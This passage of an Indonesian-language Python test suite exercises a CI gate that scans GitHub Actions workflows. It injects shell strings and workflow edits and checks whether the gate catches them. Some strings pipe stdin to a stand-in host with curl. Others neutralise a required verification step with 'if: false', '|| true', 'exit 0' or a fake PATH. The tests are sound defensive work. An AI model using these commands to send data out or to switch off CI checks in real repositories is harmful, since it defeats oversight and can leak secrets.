                        'bentuk -f=stdin dasel (pflag) berarti stdin: gerbang gagal (Audit 1857)', False)

    skenario_substitusi(tmp, 'sub987',
                        '> >(unzstd --patch-from ref; cat >> "$GITHUB_OUTPUT")',
                        '--patch-from berlaku juga di mode dekompresi unzstd: gerbang gagal (Audit 1858)', False)

    skenario_substitusi(tmp, 'sub988',
                        '> >(zstdcat --patch-from ref; cat >> "$GITHUB_OUTPUT")',
                        '--patch-from berlaku juga di zstdcat: gerbang gagal (Audit 1858)', False)

    skenario_substitusi(tmp, 'sub989',
                        '> >(c++filt -s gnu-v3; cat >> "$GITHUB_OUTPUT")',
                        '-s c++filt bernilai gaya demangling - tanpa operand ia membaca stdin: gerbang gagal (Audit 1859)', False)

    skenario_substitusi(tmp, 'sub990',
                        '> >(c++filt --format gnu-v3; cat >> "$GITHUB_OUTPUT")',
                        '--format c++filt bernilai: gerbang gagal (Audit 1859)', False)

    skenario_substitusi(tmp, 'sub991',
                        '> >(utmpdump -o hasil; cat >> "$GITHUB_OUTPUT")',
                        '-o utmpdump berkas keluaran - sumber bawaannya stdin: gerbang gagal (Audit 1860)', False)

    skenario_substitusi(tmp, 'sub992',
                        '> >(pinentry --timeout 30; cat >> "$GITHUB_OUTPUT")',
                        '--timeout pinentry bernilai detik - ia membaca perintah Assuan dari stdin: gerbang gagal (Audit 1861)', False)

    skenario_substitusi(tmp, 'sub993',
                        '> >(pinentry-curses --display :0; cat >> "$GITHUB_OUTPUT")',
                        '--display pinentry-curses bernilai - berbagi opsi pinentry: gerbang gagal (Audit 1862)', False)

    skenario_substitusi(tmp, 'sub994',
                        '> >(gpg-connect-agent --homedir /tmp; cat >> "$GITHUB_OUTPUT")',
                        '--homedir gpg-connect-agent bernilai - ia membaca perintah dari stdin: gerbang gagal (Audit 1863)', False)

    skenario_substitusi(tmp, 'sub995',
                        '> >(dirmngr --server --homedir /tmp; cat >> "$GITHUB_OUTPUT")',
                        'mode --server dirmngr membaca perintah Assuan dari stdin, --homedir bernilai: gerbang gagal (Audit 1864)', False)

    skenario_substitusi(tmp, 'sub996',
                        '> >(cpan -s -j konfig.pm; cat >> "$GITHUB_OUTPUT")',
                        '-s memaksa cpan masuk mode shell yang membaca perintah dari stdin: gerbang gagal (Audit 1865)', False)

    skenario_substitusi(tmp, 'sub997',
                        '> >(cpan -j konfig.pm; cat >> "$GITHUB_OUTPUT")',
                        'cpan -j tanpa -s mode pasang - tak membaca stdin: gerbang lolos (Audit 1865)', True)

    skenario_substitusi(tmp, 'sub998',
                        '> >(lbzip2 -n 4; cat >> "$GITHUB_OUTPUT")',
                        '-n lbzip2 satu-satunya opsi bernilai (jumlah benang): gerbang gagal (Audit 1866)', False)

    skenario_substitusi(tmp, 'sub999',
                        '> >(lbzip2 -b 2; cat >> "$GITHUB_OUTPUT")',
                        '-b bukan opsi lbzip2 - 2 adalah operand berkas: gerbang lolos (Audit 1866)', True)

    skenario_substitusi(tmp, 'sub1000',
                        '> >(plzip -B 1MiB; cat >> "$GITHUB_OUTPUT")',
                        '-B/--data-size plzip bernilai: gerbang gagal (Audit 1867)', False)

    skenario_substitusi(tmp, 'sub1001',
                        '> >(plzip --format lzip; cat >> "$GITHUB_OUTPUT")',
                        'plzip tak punya --format - nilainya operand: gerbang lolos (Audit 1867)', True)

    skenario_substitusi(tmp, 'sub1002',
                        '> >(zstdcat -o hasil; cat >> "$GITHUB_OUTPUT")',
                        '-o zstdcat berkas keluaran dari manual bersama zstd: gerbang gagal (Audit 1868)', False)

    skenario_substitusi(tmp, 'sub1003',
                        '> >(pigz -X indeks; cat >> "$GITHUB_OUTPUT")',
                        '-X/--index pigz bernilai berkas indeks: gerbang gagal (Audit 1869)', False)

    skenario_substitusi(tmp, 'sub1004',
                        '> >(unpigz --index indeks; cat >> "$GITHUB_OUTPUT")',
                        '--index unpigz bernilai menyamai pigz: gerbang gagal (Audit 1869)', False)

    skenario_substitusi(tmp, 'sub1005',
                        '> >(bunzip2 -S .zz berkas.bz2; cat >> "$GITHUB_OUTPUT")',
                        'bzip2 tak punya -S - berkas.bz2 operand sungguhan: gerbang lolos (Audit 1870)', True)

    skenario_substitusi(tmp, 'sub1006',
                        '> >(newusers -c SHA512; cat >> "$GITHUB_OUTPUT")',
                        '-c newusers ditolak biner (bukan opsi; Audit 1871 keliru): gerbang lolos (Audit 3404)', True)

    skenario_substitusi(tmp, 'sub1007',
                        '> >(doas cpan -s; cat >> "$GITHUB_OUTPUT")',
                        'doas pembungkus pewaris stdin sekelas sudo: gerbang gagal (Audit 1872)', False)

    skenario_substitusi(tmp, 'sub1008',
                        '> >(watch -n 1 cpan -s; cat >> "$GITHUB_OUTPUT")',
                        'watch meneruskan stdin ke anaknya, -n bernilai selang: gerbang gagal (Audit 1873)', False)

    skenario_substitusi(tmp, 'sub1009',
                        '> >(systemd-run --pipe cpan -s; cat >> "$GITHUB_OUTPUT")',
                        '--pipe systemd-run mewarisi stdio pemanggil seperti --scope: gerbang gagal (Audit 1874)', False)

    skenario_substitusi(tmp, 'sub1010',
                        '> >(sleep 1 & cpan -s; cat >> "$GITHUB_OUTPUT")',
                        'perintah sesudah & tunggal adalah segmen sendiri: gerbang gagal (Audit 1875)', False)

    skenario_substitusi(tmp, 'sub1012',
                        '> >(systemd-run --pipe=x cpan -s; cat >> "$GITHUB_OUTPUT")',
                        '--pipe berargumen ditolak systemd-run: gerbang lolos (Audit 1876)', True)

    skenario_substitusi(tmp, 'sub1013',
                        '> >(systemd-run --pipe --scope cpan -s; cat >> "$GITHUB_OUTPUT")',
                        '--pipe + --scope konflik: gerbang lolos (Audit 1876)', True)

    skenario_substitusi(tmp, 'sub1014',
                        '> >(watch -tn 1 cpan -s; cat >> "$GITHUB_OUTPUT")',
                        'bundel watch -tn: -n di ujung menelan nilai: gerbang gagal (Audit 1877)', False)

    skenario_substitusi(tmp, 'sub1015',
                        '> >(watch -nt cpan -s; cat >> "$GITHUB_OUTPUT")',
                        'bundel watch -nt: nilai bundel tak sah, anak tak jalan: gerbang lolos (Audit 1877)', True)

    skenario_substitusi(tmp, 'sub1016',
                        '> >(tail -s 2; cat >> "$GITHUB_OUTPUT")',
                        '-s tail bernilai (interval tidur): gerbang gagal (Audit 1878)', False)

    skenario_substitusi(tmp, 'sub1017',
                        '> >(cpio -i -I berkas.cpio; cat >> "$GITHUB_OUTPUT")',
                        '-I cpio berkas arsip sekelas -F: gerbang lolos (Audit 1879)', True)

    skenario_substitusi(tmp, 'sub1018',
                        '> >(curl --json @- https://contoh.invalid; cat >> "$GITHUB_OUTPUT")',
                        '--json curl opsi data - @- dari stdin: gerbang gagal (Audit 1880)', False)

    skenario_substitusi(tmp, 'sub1019',
                        '> >(ssh host perintah; cat >> "$GITHUB_OUTPUT")',
                        'ssh meneruskan stdin ke sesi jauh: gerbang gagal (Audit 1881)', False)

    skenario_substitusi(tmp, 'sub1020',
                        '> >(ssh -n host perintah; cat >> "$GITHUB_OUTPUT")',
                        'ssh -n mengalihkan stdin dari /dev/null: gerbang lolos (Audit 1881)', True)

    skenario_substitusi(tmp, 'sub1021',
                        '> >(ssh host -n; cat >> "$GITHUB_OUTPUT")',
                        'opsi pemutus ssh sesudah tujuan berlaku: gerbang lolos (Audit 1887)', True)

    skenario_substitusi(tmp, 'sub1022',
                        '> >(ssh -; cat >> "$GITHUB_OUTPUT")',
                        "'-' tunggal bukan tujuan ssh: gerbang lolos (Audit 1888)", True)

    skenario_substitusi(tmp, 'sub1023',
                        '> >(rsh host perintah; cat >> "$GITHUB_OUTPUT")',
                        'rsh meneruskan stdin ke perintah jauh: gerbang gagal (Audit 1894)', False)

    skenario_substitusi(tmp, 'sub1024',
                        '> >(mosquitto_pub -t topik -s; cat >> "$GITHUB_OUTPUT")',
                        'mosquitto_pub -s membaca pesan dari stdin: gerbang gagal (Audit 1895)', False)

    skenario_substitusi(tmp, 'sub1025',
                        '> >(grpcurl -d @ host:443 svc/m; cat >> "$GITHUB_OUTPUT")',
                        'grpcurl -d @ membaca badan dari stdin: gerbang gagal (Audit 1896)', False)

    skenario_substitusi(tmp, 'sub1026',
                        '> >(kubectl exec -i pod -- perintah; cat >> "$GITHUB_OUTPUT")',
                        'kubectl exec -i meneruskan stdin: gerbang gagal (Audit 1897)', False)

    skenario_substitusi(tmp, 'sub3063',
                        '> >(mail; cat >> "$GITHUB_OUTPUT")',
                        'mail telanjang mode Receive membaca perintah dari stdin: gerbang gagal (Audit 3063)', False)

    skenario_substitusi(tmp, 'sub3083',
                        '> >(mailx -f /tmp/kotak3083; cat >> "$GITHUB_OUTPUT")',
                        'mailx -f membaca perintah dari stdin: gerbang gagal (Audit 3083)', False)

    skenario_substitusi(tmp, 'sub3064',
                        '> >(kubectl apply -f -; cat >> "$GITHUB_OUTPUT")',
                        'kubectl apply -f - membaca manifest dari stdin: gerbang gagal (Audit 3064)', False)

    skenario_substitusi(tmp, 'sub3064b',
                        '> >(kubectl logs -f pod; cat >> "$GITHUB_OUTPUT")',
                        'kubectl logs -f adalah follow, bukan filename: gerbang lolos (Audit 3064)', True)

    skenario_substitusi(tmp, 'sub3077',
                        '> >(cat; echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT")',
                        'penguras lalu echo penulis: gerbang lolos (Audit 3077)', True)

    skenario_substitusi(tmp, 'sub3077b',
                        '> >(tee /tmp/log3077.txt; echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT")',
                        'tee lalu echo penulis: gerbang lolos (Audit 3077)', True)

    skenario_substitusi(tmp, 'sub3077c',
                        '> >(cat; cat >> "$GITHUB_OUTPUT")',
                        'dua penguras tanpa penulis: gerbang gagal (Audit 3077)', False)

    skenario_substitusi(tmp, 'sub3078',
                        '> >(kubectl label -f -; cat >> "$GITHUB_OUTPUT")',
                        'kubectl label -f - membaca dari stdin: gerbang gagal (Audit 3078)', False)

    skenario_substitusi(tmp, 'sub3078b',
                        '> >(kubectl apply -Rf -; cat >> "$GITHUB_OUTPUT")',
                        'kubectl bundel -Rf - mengurai ke -f -: gerbang gagal (Audit 3078)', False)

    skenario_substitusi(tmp, 'sub3078c',
                        '> >(kubectl debug -i pod -- perintah; cat >> "$GITHUB_OUTPUT")',
                        'kubectl debug -i meneruskan stdin: gerbang gagal (Audit 3078)', False)

    skenario_substitusi(tmp, 'sub3078d',
                        '> >(kubectl apply -Rf manifes.yaml; cat >> "$GITHUB_OUTPUT")',
                        'kubectl bundel -Rf berkas nyata: gerbang lolos (Audit 3078)', True)

    skenario_substitusi(tmp, 'sub3091',
                        '> >(kubectl rollout restart -f -; cat >> "$GITHUB_OUTPUT")',
                        'kubectl rollout -f - membaca dari stdin: gerbang gagal (Audit 3091)', False)

    skenario_substitusi(tmp, 'sub3091b',
                        '> >(kubectl auth reconcile -f -; cat >> "$GITHUB_OUTPUT")',
                        'kubectl auth reconcile -f - membaca dari stdin: gerbang gagal (Audit 3091)', False)

    skenario_substitusi(tmp, 'sub3065',
                        '> >(7z x -si -ttar -so; cat >> "$GITHUB_OUTPUT")',
                        '7z x -si -ttar menguras stdin sampai EOF: gerbang gagal (Audit 3065)', False)

    skenario_substitusi(tmp, 'sub3082',
                        '> >(7z x -si -tlzma -so; cat >> "$GITHUB_OUTPUT")',
                        '7z x -si -tlzma menguras stdin sampai EOF: gerbang gagal (Audit 3082)', False)

    skenario_substitusi(tmp, 'sub3092',
                        '> >(7z x -si -tppmd -so; cat >> "$GITHUB_OUTPUT")',
                        '7z x -si -tppmd menguras stdin: gerbang gagal (Audit 3092)', False)

    skenario_substitusi(tmp, 'sub3092b',
                        '> >(7z x -si -tswf -so; cat >> "$GITHUB_OUTPUT")',
                        '7z x -si -tswf menguras stdin: gerbang gagal (Audit 3092)', False)

    skenario_substitusi(tmp, 'sub3093',
                        '> >(tar -x -f /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'tar -f /dev/stdin = stdin: gerbang gagal (Audit 3093)', False)

    skenario_substitusi(tmp, 'sub3093b',
                        '> >(kubectl apply -f /proc/self/fd/0; cat >> "$GITHUB_OUTPUT")',
                        'kubectl -f /proc/self/fd/0 = stdin: gerbang gagal (Audit 3093)', False)

    skenario_substitusi(tmp, 'sub3193',
                        '> >(kubectl -f - get pods; cat >> "$GITHUB_OUTPUT")',
                        'kubectl -f - sebelum sub-perintah: gerbang gagal (Audit 3193)', False)

    skenario_substitusi(tmp, 'sub3193b',
                        '> >(kubectl -i exec pod; cat >> "$GITHUB_OUTPUT")',
                        'kubectl -i sebelum exec: gerbang gagal (Audit 3193)', False)

    skenario_substitusi(tmp, 'sub3193c',
                        '> >(kubectl --filename=- get pods; cat >> "$GITHUB_OUTPUT")',
                        'kubectl --filename=- sebelum sub-perintah: gerbang gagal (Audit 3193)', False)

    skenario_substitusi(tmp, 'sub3193d',
                        '> >(oc -i exec pod; cat >> "$GITHUB_OUTPUT")',
                        'oc -i sebelum exec: gerbang gagal (Audit 3193)', False)

    skenario_substitusi(tmp, 'sub3193e',
                        '> >(kubectl --context foo -f - get pods; cat >> "$GITHUB_OUTPUT")',
                        'kubectl nilai global --context dilompati, -f - tetap kena: gerbang gagal (Audit 3193)', False)

    skenario_substitusi(tmp, 'sub3193f',
                        '> >(kubectl -Rf - get pods; cat >> "$GITHUB_OUTPUT")',
                        'kubectl bundel -Rf - sebelum sub-perintah: gerbang gagal (Audit 3193)', False)

    skenario_substitusi(tmp, 'sub3193g',
                        '> >(kubectl get pods; cat >> "$GITHUB_OUTPUT")',
                        'kubectl get tanpa -f: gerbang lolos (Audit 3193)', True)

    skenario_substitusi(tmp, 'sub3193h',
                        '> >(kubectl --context -f get pods; cat >> "$GITHUB_OUTPUT")',
                        'kubectl -f sebagai nilai --context bukan bendera: gerbang lolos (Audit 3193)', True)

    skenario_substitusi(tmp, 'sub3093c',
                        '> >(curl -d @/dev/stdin https://contoh.invalid; cat >> "$GITHUB_OUTPUT")',
                        'curl -d @/dev/stdin = stdin: gerbang gagal (Audit 3093)', False)

    skenario_substitusi(tmp, 'sub3099',
                        '> >(zip -9@ a.zip; cat >> "$GITHUB_OUTPUT")',
                        'zip -9@ membaca daftar dari stdin: gerbang gagal (Audit 3099)', False)

    skenario_substitusi(tmp, 'sub3100',
                        '> >(socat -lf /tmp/x.log -u STDIN EXEC:/bin/cat; cat >> "$GITHUB_OUTPUT")',
                        'socat -lf menggeser alamat: gerbang gagal (Audit 3100)', False)

    skenario_substitusi(tmp, 'sub3101',
                        '> >(websocat -k ws://contoh.invalid; cat >> "$GITHUB_OUTPUT")',
                        'websocat -k boolean, alamat tak tertelan: gerbang gagal (Audit 3101)', False)

    skenario_substitusi(tmp, 'sub3165',
                        '> >(websocat --ping-interval 30 ws://contoh.invalid; cat >> "$GITHUB_OUTPUT")',
                        'websocat --ping-interval sebelum alamat tetap membaca stdin: gerbang gagal (Audit 3165)', False)

    skenario_substitusi(tmp, 'sub3165b',
                        '> >(websocat --inhibit-pongs 2 ws://contoh.invalid; cat >> "$GITHUB_OUTPUT")',
                        'websocat --inhibit-pongs bernilai sebelum alamat: gerbang gagal (Audit 3165)', False)

    skenario_substitusi(tmp, 'sub3165c',
                        '> >(websocat ws://contoh.invalid --exec-args foo; cat >> "$GITHUB_OUTPUT")',
                        'websocat alamat sebelum --exec-args tetap membaca stdin: gerbang gagal (Audit 3165)', False)

    skenario_substitusi(tmp, 'sub3102',
                        '> >(crictl exec --timeout=5 -i abc -- sh; cat >> "$GITHUB_OUTPUT")',
                        'crictl --timeout=5 tak menyembunyikan -i: gerbang gagal (Audit 3102)', False)

    skenario_substitusi(tmp, 'sub3103',
                        '> >(helm install mychart --set-file mykey=-; cat >> "$GITHUB_OUTPUT")',
                        'helm --set-file key=- membaca stdin: gerbang gagal (Audit 3103)', False)

    skenario_substitusi(tmp, 'sub3104',
                        '> >(qsv to sqlite out.db; cat >> "$GITHUB_OUTPUT")',
                        'qsv to tanpa masukan membaca stdin: gerbang gagal (Audit 3104)', False)

    skenario_substitusi(tmp, 'sub3104b',
                        '> >(qsv sqlp "select * from data"; cat >> "$GITHUB_OUTPUT")',
                        'qsv sqlp hanya SQL membaca stdin: gerbang gagal (Audit 3104)', False)

    skenario_substitusi(tmp, 'sub3104c',
                        "> >(qsv apply datefmt 'Open Date' -; cat >> \"$GITHUB_OUTPUT\")",
                        'qsv apply datefmt hantu: gerbang lolos (Audit 2195)', True)

    skenario_substitusi(tmp, 'sub3105',
                        '> >(mlr --oformat json cat; cat >> "$GITHUB_OUTPUT")',
                        'mlr --oformat menelan kata kerja: gerbang gagal (Audit 3105)', False)

    skenario_substitusi(tmp, 'sub3106',
                        '> >(localedef --prefix=out -f UTF-8 test_YY; cat >> "$GITHUB_OUTPUT")',
                        'localedef tanpa -i membaca stdin: gerbang gagal (Audit 3106)', False)

    skenario_substitusi(tmp, 'sub3107',
                        '> >(apt-key add; cat >> "$GITHUB_OUTPUT")',
                        'apt-key add telanjang membaca stdin: gerbang gagal (Audit 3107)', False)

    skenario_substitusi(tmp, 'sub3108',
                        '> >(gh secret set FOO; cat >> "$GITHUB_OUTPUT")',
                        'gh secret set tanpa --body membaca stdin: gerbang gagal (Audit 3108)', False)

    skenario_substitusi(tmp, 'sub3124',
                        '> >(gh --repo owner/repo secret set FOO; cat >> "$GITHUB_OUTPUT")',
                        'gh --repo sebelum sub tetap membaca stdin: gerbang gagal (Audit 3124)', False)

    skenario_substitusi(tmp, 'sub3156',
                        '> >(gh --input - api repos/x; cat >> "$GITHUB_OUTPUT")',
                        'gh --input sebelum subcommand api membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156b',
                        '> >(gh --jq . api repos/x --input -; cat >> "$GITHUB_OUTPUT")',
                        'gh --jq sebelum subcommand api membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156c',
                        '> >(gh --title T pr create --body-file -; cat >> "$GITHUB_OUTPUT")',
                        'gh --title sebelum pr create membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156d',
                        '> >(gh -f - secret set FOO; cat >> "$GITHUB_OUTPUT")',
                        'gh -f nilai - sebelum secret set membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156e',
                        '> >(gh --org O secret set FOO; cat >> "$GITHUB_OUTPUT")',
                        'gh --org sebelum secret set membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156f',
                        '> >(gh --field k=@- api repos/x; cat >> "$GITHUB_OUTPUT")',
                        'gh --field berisi @- membaca stdin: gerbang gagal (Audit 3157)', False)

    skenario_substitusi(tmp, 'sub3156g',
                        '> >(gh -p release create --notes-file -; cat >> "$GITHUB_OUTPUT")',
                        'gh -p bool prerelease tak menggeser release create: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156h',
                        '> >(gh --paginate api --input -; cat >> "$GITHUB_OUTPUT")',
                        'gh bool sebelum subcommand ditolak gh asli: gerbang lolos (Audit 3156)', True)

    skenario_substitusi(tmp, 'sub3156i',
                        '> >(gh -p x api repos/x --input -; cat >> "$GITHUB_OUTPUT")',
                        'gh -p bernilai preview sebelum api membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3156j',
                        '> >(gh --body-file=- pr create; cat >> "$GITHUB_OUTPUT")',
                        'gh --body-file bentuk = membaca stdin: gerbang gagal (Audit 3156)', False)

    skenario_substitusi(tmp, 'sub3109',
                        '> >(npm login --auth-type=legacy; cat >> "$GITHUB_OUTPUT")',
                        'npm login legacy membaca stdin: gerbang gagal (Audit 3109)', False)

    skenario_substitusi(tmp, 'sub3110',
                        '> >(shuf -o -i; cat >> "$GITHUB_OUTPUT")',
                        'shuf -o menelan -i sebagai nama berkas: gerbang gagal (Audit 3110)', False)

    skenario_substitusi(tmp, 'sub3111',
                        '> >(sort -o --files0-from; cat >> "$GITHUB_OUTPUT")',
                        'sort -o menelan --files0-from sebagai nama berkas: gerbang gagal (Audit 3111)', False)

    klon3112 = klon(tmp, "wf3112echo")
    p3112 = os.path.join(klon3112, ".github", "workflows",
                         "cek-wajib.yml")
    with open(p3112, encoding="utf-8") as f:
        isi3112 = f.read()
    assert 'python3 tools/verifikasi-patch.py --rentang' in isi3112
    with open(p3112, "w", encoding="utf-8") as f:
        f.write(isi3112.replace(
            'python3 tools/verifikasi-patch.py --rentang "$RENTANG"',
            "echo python3 tools/verifikasi-patch.py --rentang", 1))
    git(klon3112, "add", "-A")
    git(klon3112, "commit", "-qm", "test: skenario 3112")
    rc3112, out3112 = jalan(klon3112, [sys.executable, GERBANG,
                                       "--hanya-workflow"])
    periksa("pemanggilan gerbang diganti echo: gerbang gagal "
            "(Audit 3112)",
            rc3112 != 0 and rc3112 != 124
            and "kehilangan langkah wajib" in out3112)
    shutil.rmtree(klon3112, ignore_errors=True)

    for nama3477, suntik3477 in (
            ("wf3477iffalse",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: false\n")),
            ("wf3477coe",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        continue-on-error: true\n")),
            ("wf3477ortrue",
             ('python3 tools/verifikasi-patch.py --rentang "$RENTANG"',
              'python3 tools/verifikasi-patch.py --rentang "$RENTANG"'
              " || true"))):
        klon3477 = klon(tmp, nama3477)
        p3477 = os.path.join(klon3477, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3477, encoding="utf-8") as f:
            isi3477 = f.read()
        assert suntik3477[0] in isi3477, nama3477
        with open(p3477, "w", encoding="utf-8") as f:
            f.write(isi3477.replace(suntik3477[0], suntik3477[1], 1))
        git(klon3477, "add", "-A")
        git(klon3477, "commit", "-qm", "test: skenario 3477")
        rc3477, out3477 = jalan(klon3477, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("langkah wajib dinetralkan " + nama3477
                + ": gerbang gagal (Audit 3477)",
                rc3477 != 0 and rc3477 != 124
                and "dinetralkan" in out3477)
        shutil.rmtree(klon3477, ignore_errors=True)

    for nama3559, suntik3559 in (
            ("wf3559ifnot",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: ${{ !true }}\n")),
            ("wf3559ifalways",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: ${{ always() && false }}\n")),
            ("wf3559ifschedule",
             ("if: always() && (github.event_name == 'pull_request'"
              " || needs.saring-push.outputs.lanjut == 'true')",
              "if: ${{ github.event_name == 'schedule' }}")),
            ("wf3559coeexpr",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        continue-on-error: ${{ true }}\n")),
            ("wf3559orecho",
             ("run: bash scripts/cek-cepat.sh",
              "run: bash scripts/cek-cepat.sh || echo diabaikan")),
            ("wf3559pipa",
             ("run: bash scripts/cek-cepat.sh",
              "run: bash scripts/cek-cepat.sh | true")),
            ("wf3559exit0",
             ("run: bash scripts/cek-cepat.sh",
              "run: bash scripts/cek-cepat.sh; exit 0")),
            ("wf3559setplus",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          set +e\n"
              "          bash scripts/cek-cepat.sh\n"
              "          echo selesai")),
            ("wf3559shell",
             ("run: bash scripts/cek-cepat.sh",
              "shell: true {0}\n"
              "        run: bash scripts/cek-cepat.sh")),
            ("wf3559defaults",
             ("    timeout-minutes: 75\n",
              "    timeout-minutes: 75\n    defaults:\n"
              "      run:\n        shell: true {0}\n")),
            ("wf3559wd",
             ("run: bash scripts/cek-cepat.sh",
              "working-directory: palsu\n"
              "        run: bash scripts/cek-cepat.sh")),
            ("wf3559envpath",
             ("run: bash scripts/cek-cepat.sh",
              "env:\n          PATH: /palsu:/usr/bin\n"
              "        run: bash scripts/cek-cepat.sh")),
            ("wf3559prcabang",
             ("  pull_request:\n",
              "  pull_request:\n"
              "    branches: [branch-tidak-ada]\n")),
            ("wf3559container",
             ("    timeout-minutes: 75\n",
              "    timeout-minutes: 75\n"
              "    container: contoh/palsu:latest\n")),
            ("wf3559selfhosted",
             ("    runs-on: ubuntu-24.04\n    # Audit 1380",
              "    runs-on: [self-hosted, palsu]\n"
              "    # Audit 1380"))):
        klon3559 = klon(tmp, nama3559)
        p3559 = os.path.join(klon3559, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3559, encoding="utf-8") as f:
            isi3559 = f.read()
        assert suntik3559[0] in isi3559, nama3559
        with open(p3559, "w", encoding="utf-8") as f:
            f.write(isi3559.replace(suntik3559[0],
                                    suntik3559[1], 1))
        git(klon3559, "add", "-A")
        git(klon3559, "commit", "-qm", "test: skenario 3559")
        rc3559, out3559 = jalan(klon3559, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("langkah wajib dinetralkan " + nama3559
                + ": gerbang gagal (Audit 3559)",
                rc3559 != 0 and rc3559 != 124
                and "dinetralkan" in out3559)
        shutil.rmtree(klon3559, ignore_errors=True)

    # Audit 3631: if: yang tak pernah benar di jalur
    # hijau dan ekspresi di luar tata bahasa whitelist
    # wajib gagal (fail-closed), bukan dianggap aman.
    for nama3631, suntik3631 in (
            ("wf3631failure",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: failure()\n")),
            ("wf3631cancelled",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: cancelled()\n")),
            ("wf3631bukanpr",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: github.event_name != 'pull_request'\n")),
            ("wf3631pushsaja",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: github.event_name == 'push'\n")),
            ("wf3631refmain",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: github.ref == 'refs/heads/main'\n")),
            ("wf3631steps",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: steps.takada.outputs.x == 'true'\n")),
            ("wf3631env",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: env.TAKADA == 'x'\n")),
            ("wf3631satudua",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: ${{ 1 == 2 }}\n")),
            ("wf3631contains",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: ${{ contains('abc', 'z') }}\n")),
            ("wf3631fromjson",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: ${{ fromJSON('false') }}\n")),
            ("wf3631kontradiksi",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        if: github.event_name == 'push'"
              " && github.event_name == 'pull_request'\n")),
            ("wf3631coematrix",
             ("- name: Verifikasi patch (tanpa SDK Android)\n",
              "- name: Verifikasi patch (tanpa SDK Android)\n"
              "        continue-on-error: ${{ matrix.x }}\n")),
            ("wf3631jobpush",
             ("if: always() && (github.event_name == 'pull_request'",
              "if: always() && github.event_name == 'push'"
              " && (github.event_name == 'pull_request'")),
            ("wf3631tanpaalways",
             ("if: always() && (github.event_name == 'pull_request'",
              "if: (github.event_name == 'pull_request'"))):
        klon3631 = klon(tmp, nama3631)
        p3631 = os.path.join(klon3631, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3631, encoding="utf-8") as f:
            isi3631 = f.read()
        assert suntik3631[0] in isi3631, nama3631
        with open(p3631, "w", encoding="utf-8") as f:
            f.write(isi3631.replace(suntik3631[0],
                                    suntik3631[1], 1))
        git(klon3631, "add", "-A")
        git(klon3631, "commit", "-qm", "test: skenario 3631")
        rc3631, out3631 = jalan(klon3631, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("if/coe penanda tak terbukti jalan " + nama3631
                + ": gerbang gagal (Audit 3631)",
                rc3631 != 0 and rc3631 != 124
                and "dinetralkan" in out3631)
        shutil.rmtree(klon3631, ignore_errors=True)

    # Audit 3632: pemicu gerbang dipin kanonis -
    # mematikan/menyaring pemicu bentuk apa pun gagal.
    for nama3632, berkas3632, suntik3632 in (
            ("wf3632hapuspr", "cek-wajib.yml",
             ("  pull_request:\n", "")),
            ("wf3632hapuspush", "cek-wajib.yml",
             ("  push:\n    branches: [main]\n", "")),
            ("wf3632negasi", "cek-wajib.yml",
             ("  pull_request:\n",
              "  pull_request:\n"
              "    branches: ['**', '!main']\n")),
            ("wf3632cabangignore", "cek-wajib.yml",
             ("  pull_request:\n",
              "  pull_request:\n"
              "    branches-ignore: [main]\n")),
            ("wf3632pathsignore", "cek-wajib.yml",
             ("  pull_request:\n",
              "  pull_request:\n"
              "    paths-ignore: ['**']\n")),
            ("wf3632prpaths", "cek-wajib.yml",
             ("  pull_request:\n",
              "  pull_request:\n"
              "    paths: ['tak-ada/**']\n")),
            ("wf3632pushnegasi", "cek-wajib.yml",
             ("    branches: [main]\n",
              "    branches: [main, '!main']\n")),
            ("wf3632tags", "cek-wajib.yml",
             ("    branches: [main]\n",
              "    tags: ['v*']\n")),
            ("wf3632prt", "cek-wajib.yml",
